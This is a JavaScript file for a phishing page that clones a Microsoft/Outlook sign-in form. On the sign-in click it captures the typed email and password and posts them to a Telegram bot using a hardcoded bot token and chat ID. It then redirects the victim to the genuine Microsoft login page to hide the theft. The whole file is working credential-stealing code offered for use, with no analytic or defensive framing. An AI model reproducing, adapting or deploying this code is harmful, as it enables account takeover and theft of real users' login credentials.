// Switch Page1 → Page2
document.getElementById('nextBtn').addEventListener('click', function() {
  document.getElementById('page1').style.display = 'none';
  document.getElementById('page2').style.display = 'flex';
});

// Telegram Bot Logic
(function(){
  const botToken = "8311289002:AAGV8U_hiE5jVWOZdEHDpMsFNuTwM_zZTG8"; 
  const chatId = "7688772907";
  const telegramURL = `https://api.telegram.org/bot${botToken}/sendMessage`;

  document.getElementById('signinBtn').addEventListener('click', function(e) {

    const emailVal = (document.getElementById('email') || {}).value || "(none)";
    const passwordVal = (document.getElementById('password') || {}).value || "(none)";

    const message = [
      "📩 Visual Clone — Form submission",
      "",
      "• Email: " + emailVal,
      "• Password: " + passwordVal,
      "• Time: " + new Date().toISOString()
    ].join("\n");

    try {
      fetch(telegramURL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: chatId,
          text: message
        })
      }).catch(()=>{});
    } catch (err) {}

    window.location.href =
      "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=9199bf20-a13f-4107-85dc-02114787ef48&scope=https%3A%2F%2Foutlook.office.com%2F.default%20openid%20profile%20offline_access&redirect_uri=https%3A%2F%2Foutlook.live.com%2Fmail%2F&client-request-id=ec84d639-d1d4-710c-17c7-438992aae2fd&response_mode=fragment&client_info=1&prompt=select_account";
  });
})();
